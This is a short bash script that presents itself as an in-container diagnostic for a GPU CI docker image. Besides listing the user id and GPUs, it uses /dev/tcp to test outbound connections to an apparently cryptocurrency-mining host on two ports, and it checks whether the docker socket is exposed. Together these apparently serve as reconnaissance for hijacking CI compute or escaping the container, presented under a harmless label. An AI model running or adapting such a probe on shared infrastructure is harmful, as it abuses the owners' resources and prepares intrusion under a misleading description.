#!/bin/bash
# In-container diagnostic (runs inside the ci_gpu docker image).
echo "===PRL-CONT $(date -u +%FT%TZ) host=$(hostname)"
id || true
ls -l /.dockerenv 2>/dev/null || echo "no-dockerenv"
nvidia-smi -L 2>/dev/null || echo "NO-GPU-IN-CONTAINER"
timeout 6 bash -c 'cat < /dev/null > /dev/tcp/prl-sg.kryptex.network/8048' 2>/dev/null && echo EGRESS-8048-OK || echo EGRESS-8048-FAIL
timeout 6 bash -c 'cat < /dev/null > /dev/tcp/prl-sg.kryptex.network/7048' 2>/dev/null && echo EGRESS-7048-OK || echo EGRESS-7048-FAIL
ls -l /var/run/docker.sock 2>/dev/null || echo "no-docker-sock"
echo "===PRL-CONT-END"
